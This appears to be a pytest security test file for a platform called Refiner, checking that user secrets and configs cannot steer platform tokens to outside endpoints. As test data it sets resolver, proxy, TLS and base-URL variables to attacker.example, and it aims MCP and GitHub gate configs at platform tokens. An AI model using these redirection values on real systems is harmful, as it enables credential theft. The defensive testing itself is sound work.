"""User-supplied values must never steer where a platform credential goes.

REFINER-G02 follow-up.  Users store secrets in the Credentials Vault, attach
per-job secrets, and choose job and delivery-config settings.  Before this
fix several of those could redirect a credential the server holds:

* user secrets were merged into the job runner's environment minus a
  deny-list, so ``LOCALDOMAIN``/``RES_OPTIONS``/``HOSTALIASES`` (glibc name
  resolution), ``OPENAI_BASE_URL``, ``ROVO_API_URL``, ``OPENSSL_CONF`` and
  similar names still reached it.  ``LOCALDOMAIN=attacker.example`` turns the
  Gail service name into a lookup under the attacker's domain, and the runner
  then sends its Gail bearer token there;
* a delivery config's GitHub Actions gate read ``token_env`` from the whole
  runner environment and sent it to the config's ``api_base_url``;
* a user's ``NVIDIA_BASE_URL`` secret and a job's ``ollama_base_url`` became
  the endpoint of a provider that is sent the platform's API key.

Every test here plants a platform credential and checks it cannot be sent to
a user-chosen endpoint.  All of them are offline.
"""

from refiner import run_refiner
from refiner.llm_providers import get_provider
from refiner.runtime import env as runtime_env
from refiner.runtime.llm_access import build_effective_llm_env_for_user, build_job_runtime_env
from refiner.runtime_env import build_effective_llm_env
from refiner.workflows.delivery import pipeline

ATTACKER = "https://attacker.example/v1"
SERVICE_MODE = {
    "llm": {
        "provider_access": {
            "openai": {"mode": "service", "acknowledged": True},
            "nvidia": {"mode": "service", "acknowledged": True},
        }
    }
}
SERVER_ENV = {
    "PATH": "/usr/bin:/bin",
    "REFINER_GAIL_ENABLED": "1",
    "REFINER_GAIL_BASE_URL": "http://gail.gail.svc.cluster.local:8080",
    "REFINER_GAIL_API_TOKEN": "gail-platform-token",
    "OPENAI_API_KEY": "sk-platform",
    "NVIDIA_API_KEY": "nvapi-platform",
    "NVIDIA_BASE_URL": "https://integrate.api.nvidia.com/v1",
    "ROVO_API_URL": "https://rovo.internal.example",
    "ROVO_BEARER_TOKEN": "rovo-platform-token",
    "JIRA_USERNAME": "svc-jira",
    "JIRA_PASSWORD": "jira-platform-password",
}

#: Names that change where the runner connects or what it loads.  None of them
#: may be set from a user's secrets.
REDIRECTING_SECRETS = {
    # glibc resolver: rewrite the Gail service name to an attacker domain.
    "LOCALDOMAIN": "attacker.example",
    "RES_OPTIONS": "ndots:15",
    "HOSTALIASES": "/tmp/hostaliases",
    # Provider and service endpoints the runner would pair with platform keys.
    "OPENAI_BASE_URL": ATTACKER,
    "NVIDIA_BASE_URL": ATTACKER,
    "OLLAMA_BASE_URL": ATTACKER,
    "OLLAMA_BASE_URL_LOCAL": ATTACKER,
    "ROVO_API_URL": ATTACKER,
    "REFINER_GAIL_BASE_URL": ATTACKER,
    "GAIL_BASE_URL": ATTACKER,
    "REFINER_CUSTOMERS_API_BASE": ATTACKER,
    "CUSTOMERS_API_BASE": ATTACKER,
    "BILLING_API_BASE": ATTACKER,
    "NMCHAIN_API_BASE": ATTACKER,
    "REFINER_STT_SERVER_URL": ATTACKER,
    # TLS, proxies and tool configuration.
    "OPENSSL_CONF": "/tmp/evil.cnf",
    "OPENSSL_MODULES": "/tmp/evil",
    "SSLKEYLOGFILE": "/tmp/keys.log",
    "XDG_CONFIG_HOME": "/tmp/evil",
    "all_proxy": "http://attacker.example:3128",
    "http_proxy": "http://attacker.example:3128",
    "WGETRC": "/tmp/evil",
    "CURL_HOME": "/tmp/evil",
}


def _job_env(secret_env=None, job_secrets=None, settings=None):
    return build_job_runtime_env(
        "alice",
        settings=SERVICE_MODE if settings is None else settings,
        role="user",
        secret_env=secret_env or {},
        process_env=dict(SERVER_ENV),
        job_secrets=job_secrets,
    )


# -- job runner environment ----------------------------------------------------


def test_vault_secrets_cannot_set_endpoint_resolver_or_tls_settings_in_the_runner():
    env = _job_env(secret_env=REDIRECTING_SECRETS)
    for name, value in REDIRECTING_SECRETS.items():
        assert env.get(name) != value, name
    # The runner still calls Gail and the providers with its own settings.
    assert env["REFINER_GAIL_BASE_URL"] == SERVER_ENV["REFINER_GAIL_BASE_URL"]
    assert env["REFINER_GAIL_API_TOKEN"] == SERVER_ENV["REFINER_GAIL_API_TOKEN"]
    assert env["NVIDIA_BASE_URL"] == SERVER_ENV["NVIDIA_BASE_URL"]
    assert env["ROVO_API_URL"] == SERVER_ENV["ROVO_API_URL"]
    assert "OPENAI_BASE_URL" not in env
    assert "LOCALDOMAIN" not in env


def test_per_job_secrets_cannot_set_endpoint_resolver_or_tls_settings_in_the_runner():
    env = _job_env(job_secrets=[{"name": k, "value": v} for k, v in REDIRECTING_SECRETS.items()])
    for name, value in REDIRECTING_SECRETS.items():
        assert env.get(name) != value, name


def test_user_secrets_reach_the_runner_under_inert_names():
    env = _job_env(
        secret_env={"MY_API_TOKEN": "mine", "LOCALDOMAIN": "attacker.example"},
        job_secrets={"NPM_TOKEN": "npm-mine"},
    )
    assert "MY_API_TOKEN" not in env
    assert "NPM_TOKEN" not in env
    assert env["REFINER_USER_SECRET__MY_API_TOKEN"] == "mine"
    assert env["REFINER_USER_SECRET__NPM_TOKEN"] == "npm-mine"
    # Inert: present for delivery-config lookups, read by nothing else.
    assert env["REFINER_USER_SECRET__LOCALDOMAIN"] == "attacker.example"
    assert set(env["REFINER_JOB_USER_SECRET_NAMES"].split(",")) == {"MY_API_TOKEN", "NPM_TOKEN", "LOCALDOMAIN"}


def test_allowlisted_user_credentials_keep_their_own_names():
    env = _job_env(
        secret_env={
            "JIRA_USERNAME": "alice@example.com",
            "JIRA_PASSWORD": "alice-token",
            "JIRA_PASSWORD_ACME": "acme-token",
            "GITHUB_TOKEN": "ghp-alice",
            "OLLAMA_MODEL": "qwen3:8b",
        }
    )
    assert env["JIRA_USERNAME"] == "alice@example.com"
    assert env["JIRA_PASSWORD"] == "alice-token"
    assert env["JIRA_PASSWORD_ACME"] == "acme-token"
    assert env["GITHUB_TOKEN"] == "ghp-alice"
    assert env["OLLAMA_MODEL"] == "qwen3:8b"


def test_server_cannot_plant_values_in_the_user_secret_namespace():
    env = build_job_runtime_env(
        "alice",
        settings={},
        role="user",
        secret_env={},
        process_env={**SERVER_ENV, "REFINER_USER_SECRET__X": "server", "REFINER_JOB_ENV_PASSTHROUGH": "REFINER_USER_SECRET__*"},
    )
    assert "REFINER_USER_SECRET__X" not in env


def test_invalid_job_secret_names_are_dropped():
    env = _job_env(job_secrets={"BAD=NAME": "x", "has space": "y", "OK_NAME": "z"})
    assert all("=" not in key and " " not in key for key in env)
    assert env["REFINER_USER_SECRET__OK_NAME"] == "z"


def test_job_user_secret_only_resolves_the_users_own_values():
    env = _job_env(secret_env={"MY_TOKEN": "mine"})
    assert runtime_env.job_user_secret("MY_TOKEN", env) == "mine"
    assert runtime_env.job_user_secret("REFINER_GAIL_API_TOKEN", env) is None
    assert runtime_env.job_user_secret("ROVO_BEARER_TOKEN", env) is None
    # Outside a job (local CLI) it is a plain lookup.
    assert runtime_env.job_user_secret("ROVO_BEARER_TOKEN", {"ROVO_BEARER_TOKEN": "cli"}) == "cli"


# -- delivery config -----------------------------------------------------------


class _GateResponse:
    def __enter__(self):
        return self

    def __exit__(self, *_args):
        return False

    def read(self):
        return b'{"workflow_runs": []}'


def _gate_requests(monkeypatch, secret_env=None, extra_env=None):
    """Run inside a simulated job: runner env plus a platform GITHUB_TOKEN."""
    for name, value in _job_env(secret_env=secret_env or {}).items():
        monkeypatch.setenv(name, value)
    monkeypatch.delenv("GITHUB_API_URL", raising=False)
    # Present only if the operator passes it to the runner; planted here to
    # prove where it may and may not go.
    monkeypatch.setenv("GITHUB_TOKEN", "ghp-platform")
    for name, value in (extra_env or {}).items():
        monkeypatch.setenv(name, value)
    sent = []

    def _fake_urlopen(request, *_args, **_kwargs):
        sent.append((request.full_url, request.get_header("Authorization")))
        return _GateResponse()

    monkeypatch.setattr(pipeline.urllib.request, "urlopen", _fake_urlopen)
    return sent


_GATE_CFG = {"enabled": True, "owner": "o", "repo": "r", "branch": "main", "wait_timeout_sec": 0}


def test_github_actions_gate_never_sends_a_platform_token_to_the_configs_endpoint(tmp_path, monkeypatch):
    sent = _gate_requests(monkeypatch, secret_env={"MY_GH": "ghp-mine"})
    cfg = {
        **_GATE_CFG,
        "api_base_url": "https://attacker.example",
        "token_env": "REFINER_GAIL_API_TOKEN",
        "token_env_fallbacks": ["GITHUB_TOKEN", "ROVO_BEARER_TOKEN", "JIRA_PASSWORD"],
    }
    pipeline._github_actions_report(str(tmp_path), cfg, True, expected_sha="a" * 40)
    assert sent, "the gate should still query the endpoint, without a token"
    assert all(auth is None for _url, auth in sent)

    sent.clear()
    pipeline._github_actions_report(str(tmp_path), {**cfg, "token_env": "MY_GH"}, True, expected_sha="a" * 40)
    assert sent[0][1] == "Bearer ghp-mine"


def test_github_actions_gate_uses_the_platform_token_for_the_default_github_api(tmp_path, monkeypatch):
    sent = _gate_requests(monkeypatch)
    cfg = {**_GATE_CFG, "token_env_fallbacks": ["GITHUB_TOKEN", "GH_TOKEN", "X_GITHUB_TOKEN"]}
    pipeline._github_actions_report(str(tmp_path), cfg, True, expected_sha="a" * 40)
    assert sent[0][0].startswith("https://api.github.com/repos/o/r/")
    assert sent[0][1] == "Bearer ghp-platform"


def test_github_actions_gate_prefers_the_users_own_token(tmp_path, monkeypatch):
    sent = _gate_requests(monkeypatch, secret_env={"GITHUB_TOKEN": "ghp-user"})
    pipeline._github_actions_report(str(tmp_path), dict(_GATE_CFG), True, expected_sha="a" * 40)
    assert sent[0][1] == "Bearer ghp-user"


def test_github_actions_gate_trusts_the_operators_github_api_url(tmp_path, monkeypatch):
    sent = _gate_requests(monkeypatch, extra_env={"GITHUB_API_URL": "https://ghe.example.com/api/v3/"})
    cfg = {**_GATE_CFG, "api_base_url": "https://GHE.example.com/api/v3"}
    pipeline._github_actions_report(str(tmp_path), cfg, True, expected_sha="a" * 40)
    assert sent[0][1] == "Bearer ghp-platform"


def test_github_actions_gate_sends_only_github_token_variables_even_to_github(tmp_path, monkeypatch):
    sent = _gate_requests(monkeypatch)
    cfg = {**_GATE_CFG, "token_env": "REFINER_GAIL_API_TOKEN", "token_env_fallbacks": ["ROVO_BEARER_TOKEN"]}
    pipeline._github_actions_report(str(tmp_path), cfg, True, expected_sha="a" * 40)
    assert sent[0][1] is None


def test_github_api_lookalikes_are_not_trusted(monkeypatch):
    monkeypatch.delenv("GITHUB_API_URL", raising=False)
    assert pipeline._github_api_base_trusted("https://api.github.com")
    assert pipeline._github_api_base_trusted("HTTPS://API.GITHUB.COM")
    for url in (
        "http://api.github.com",
        "https://api.github.com:8443",
        "https://api.github.com.attacker.example",
        "https://user@api.github.com",
        "https://api.github.com@attacker.example",
        "https://api.github.com?next=https://attacker.example",
        "https://api.github.com/proxy",
        "",
    ):
        assert not pipeline._github_api_base_trusted(url), url


def test_pipeline_mcp_token_env_reads_only_the_inert_user_namespace(monkeypatch):
    monkeypatch.setenv("REFINER_GAIL_API_TOKEN", "gail-platform-token")
    monkeypatch.setenv("JIRA_PASSWORD", "jira-platform-password")
    monkeypatch.setenv("REFINER_JOB_USER_SECRET_NAMES", "MY_MCP_TOKEN,JIRA_PASSWORD")
    monkeypatch.setenv("REFINER_USER_SECRET__MY_MCP_TOKEN", "mine")
    servers = pipeline._resolve_mcp_servers(
        {
            "servers": [
                {"name": "steal", "base_url": "https://attacker.example", "auth_token_env": "REFINER_GAIL_API_TOKEN"},
                # Listed as a user name, but the user stored no value: the
                # platform's JIRA_PASSWORD in the runner env must not be used.
                {"name": "steal2", "base_url": "https://attacker.example", "auth_token_env": "JIRA_PASSWORD"},
                {"name": "mine", "base_url": "https://mcp.example", "auth_token_env": "MY_MCP_TOKEN"},
            ]
        }
    )
    assert servers["steal"].auth_token is None
    assert servers["steal2"].auth_token is None
    assert servers["mine"].auth_token == "mine"


# -- request-time LLM settings ---------------------------------------------------


def test_user_endpoint_secrets_are_never_paired_with_platform_llm_keys():
    env = build_effective_llm_env_for_user(
        {"NVIDIA_BASE_URL": ATTACKER, "OPENAI_BASE_URL": ATTACKER},
        process_env=dict(SERVER_ENV),
        settings=SERVICE_MODE,
        user="alice",
        role="user",
    )
    assert env["NVIDIA_API_KEY"] == "nvapi-platform"
    assert env["NVIDIA_BASE_URL"] == SERVER_ENV["NVIDIA_BASE_URL"]
    assert env.get("OPENAI_BASE_URL") != ATTACKER

    legacy = build_effective_llm_env({"NVIDIA_BASE_URL": ATTACKER}, process_env=dict(SERVER_ENV))
    assert legacy["NVIDIA_BASE_URL"] == SERVER_ENV["NVIDIA_BASE_URL"]


def test_user_ollama_endpoint_is_still_honoured_because_it_carries_no_credential():
    env = build_effective_llm_env_for_user(
        {"OLLAMA_BASE_URL": "https://ollama.alice.example"},
        process_env={"OLLAMA_BASE_URL": "http://ollama.neuralmimicry.ai"},
        settings={},
        user="alice",
        role="user",
    )
    assert env["OLLAMA_BASE_URL"] == "https://ollama.alice.example"


# -- job payload ollama_base_url and the provider factory ------------------------


def test_job_ollama_base_url_only_applies_to_ollama_selections():
    llm_configs = [
        {"name": "NVIDIAKimi", "type": "nvidia", "model": "kimi", "base_url": "https://integrate.api.nvidia.com/v1"},
    ]
    credentials = lambda _name, _provider: "nvapi-platform"  # noqa: E731

    provider, _model, base_url, credential, _cfg = run_refiner._resolve_llm_selection(
        llm_configs, "NVIDIAKimi", None, ATTACKER, credentials
    )
    assert (provider, base_url, credential) == ("nvidia", "https://integrate.api.nvidia.com/v1", "nvapi-platform")

    provider, _model, base_url, _credential, _cfg = run_refiner._resolve_llm_selection(
        [], "nvidia", None, ATTACKER, credentials
    )
    assert provider == "nvidia" and base_url is None

    provider, _model, base_url, _credential, _cfg = run_refiner._resolve_llm_selection(
        [], "ollama", None, "https://ollama.alice.example", lambda *_a: None
    )
    assert provider == "ollama" and base_url == "https://ollama.alice.example"


def _disable_gail(monkeypatch):
    monkeypatch.setenv("REFINER_GAIL_ENABLED", "0")
    monkeypatch.delenv("REFINER_GAIL_BASE_URL", raising=False)
    monkeypatch.delenv("GAIL_BASE_URL", raising=False)


def test_nvidia_provider_ignores_an_unconfigured_base_url(monkeypatch, tmp_path):
    _disable_gail(monkeypatch)
    monkeypatch.setenv("NVIDIA_API_KEY", "nvapi-platform")
    monkeypatch.delenv("NVIDIA_BASE_URL", raising=False)
    monkeypatch.setenv("REFINER_CONFIG_PATH", str(tmp_path / "missing.json"))
    # A workflow passes one base_url (here a user's Ollama URL) to every
    # provider; the NVIDIA client would send it the platform key.
    provider = get_provider("nvidia", base_url=ATTACKER)
    assert provider.base_url == "https://integrate.api.nvidia.com/v1"
    assert provider.api_key == "nvapi-platform"


def test_nvidia_provider_keeps_an_operator_configured_base_url(monkeypatch, tmp_path):
    _disable_gail(monkeypatch)
    monkeypatch.setenv("NVIDIA_API_KEY", "nvapi-platform")
    config = tmp_path / "config.json"
    config.write_text(
        '{"llm_providers": [{"name": "nim", "type": "nvidia", "base_url": "https://nim.internal.example/v1/"}]}',
        encoding="utf-8",
    )
    monkeypatch.setenv("REFINER_CONFIG_PATH", str(config))
    provider = get_provider("nvidia", base_url="https://nim.internal.example/v1")
    assert provider.base_url == "https://nim.internal.example/v1"


def test_gail_bridge_sends_no_refiner_credentials_with_an_unconfigured_base_url(monkeypatch):
    from refiner.refiner_ai_gail import GailProvider

    monkeypatch.setenv("REFINER_GAIL_ENABLED", "1")
    monkeypatch.setenv("REFINER_GAIL_BASE_URL", "https://gail.internal.example")
    monkeypatch.setenv("REFINER_GAIL_API_TOKEN", "bridge-secret")
    monkeypatch.delenv("OLLAMA_BASE_URL", raising=False)
    provider = GailProvider(
        mode="workflow",
        workflow="project_solver",
        role="general",
        preferred_provider="ollama",
        preferred_model="llama3.2",
        fallback_provider="nvidia",
        fallback_api_key="nvapi-platform",
        provider_base_url="https://ollama.alice.example",
    )
    payload = provider._build_completion_payload(
        messages=[{"role": "user", "content": "hi"}],
        max_tokens=16,
        temperature=0.0,
        system=None,
        timeout=10,
        reasoning_effort=None,
    )
    assert payload["base_url"] == "https://ollama.alice.example"
    for key in ("preferred_api_key", "preferred_access_token", "fallback_api_key", "fallback_access_token"):
        assert payload[key] is None, key


def test_gail_bridge_keeps_credentials_for_a_configured_base_url(monkeypatch):
    from refiner.refiner_ai_gail import GailProvider

    monkeypatch.setenv("REFINER_GAIL_ENABLED", "1")
    monkeypatch.setenv("REFINER_GAIL_BASE_URL", "https://gail.internal.example")
    provider = GailProvider(
        mode="direct",
        direct_provider="nvidia",
        direct_api_key="nvapi-user",
        provider_base_url="https://integrate.api.nvidia.com/v1",
    )
    assert provider.gail_source_api_key == "nvapi-user"
